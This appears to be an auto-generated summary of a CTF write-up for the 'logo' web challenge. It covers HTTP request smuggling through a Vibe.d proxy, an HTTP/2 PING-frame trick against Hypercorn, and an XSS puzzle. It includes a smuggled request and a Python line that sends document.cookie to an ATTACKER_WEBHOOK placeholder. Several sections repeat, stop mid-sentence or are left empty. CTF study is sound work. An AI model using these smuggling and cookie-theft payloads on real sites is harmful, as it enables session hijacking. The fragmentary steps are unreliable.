# logo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB8983DA013C50DB`
> Repository: infobahnctf/CTF-2025
> Original path: web/logo/README.md
> Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/web/logo/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF 2025
**Difficulty:** 

## Description

1. Trying to bypass Basic Auth?? → READ THE CHALLENGE DESCRIPTION!!!!!!!!!!!!!!!!!!!!! 2. I hope you’ve already seen my bug report. 3. We don’t see Quart/Hypercorn very often in CTFs, right? How do they differ from Flask/Werkzeug (Gunicorn)?

## Concept

1. Trying to bypass Basic Auth?? → READ THE CHALLENGE DESCRIPTION!!!!!!!!!!!!!!!!!!!!! 2. I hope you’ve already seen my bug report. 3. We don’t see Quart/Hypercorn very often in CTFs, right? How do they differ from Flask/Werkzeug (Gunicorn)?

## Objective

Reproduce the documented solution for logo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1: Request smuggling
- Step 4: Making use of HTTP/2
- Step 5: XSS puzzle
- Step 5: XSS puzzle (command 2)

## Tools

python

## Phases

### analysis: Step 1: Request smuggling

This is a 1-day challenge based on the vulnerability for Vibe.d I reported. The HTTP parser used in Vibe.d has a vulnerability which prioritizes Content-Length header over Transfer-Encoding header, which is against RFC 9112 § 6.3. This causes request smuggling when Vibe.d is used as a proxy. (If you are not familiar with request smuggling, you should checkout this blog and video.) The POC in the github advisories looks like this. This doesn't work in this challenge, so we need to understand how

Documented artifact:
GET / HTTP/1.1
Host: localhost
Content-Length: 65
Transfer-Encoding: x, chunked

0

GET /secret HTTP/1.1
Host: localhost
Content-Length: 0

### analysis: Step 4: Making use of HTTP/2

We can now include the whole TCP stream as a response body. For example, if we can include an XSS payload in a response header, then it will be parsed as a response body instead and causes XSS. Unfortunately, we can hardly control the response header in Hypercorn either. If we can't find a gadget using HTTP/1.1, what about _HTTP/2_? Hypercorn supports HTTP/2 natively, and supports HTTP/2 with Prior Knowledge as well. This is, when you send the following request to the server: the following reque

Documented artifact:
\x00\x00\x08\x06\x01\x00\x00\x00\x00

**Expected:** PRI * HTTP/2.0

SM

### analysis: Step 5: XSS puzzle

We can somewhat control the response body now, but we only have 8 bytes. We can send multiple PING frames, but junk (\x00\x00\x08\x06\x01\x00\x00\x00\x00) will be inserted between each 8 bytes. Can we make XSS payload in this condition? tag doesn't work because the closing tag contains 9 bytes, and we cannot modify this. If we are going to use DOM event, we need the length of the event name to be less than 6 because onXXX= is 8 bytes. Looking at the PortSwigger XSS cheat sheet to find such event

Documented artifact:

### analysis: Step 5: XSS puzzle (command 2)

We can somewhat control the response body now, but we only have 8 bytes. We can send multiple PING frames, but junk (\x00\x00\x08\x06\x01\x00\x00\x00\x00) will be inserted between each 8 bytes. Can we make XSS payload in this condition? tag doesn't work because the closing tag contains 9 bytes, and we cannot modify this. If we are going to use DOM event, we need the length of the event name to be less than 6 because onXXX= is 8 bytes. Looking at the PortSwigger XSS cheat sheet to find such event

```python
ATTACKER_WEBHOOK = "..."
payload = f"document.location.assign(`{ATTACKER_WEBHOOK}?`+document.cookie)"
payloads = [
    b"   ",
    b""
]
```

## Source

- Repository: `infobahnctf/CTF-2025`
- Path: `web/logo/README.md`
- Commit: `4fd49c2a87ef83fbb19d5eb674b149c99a43122d`
- URL: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/web/logo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
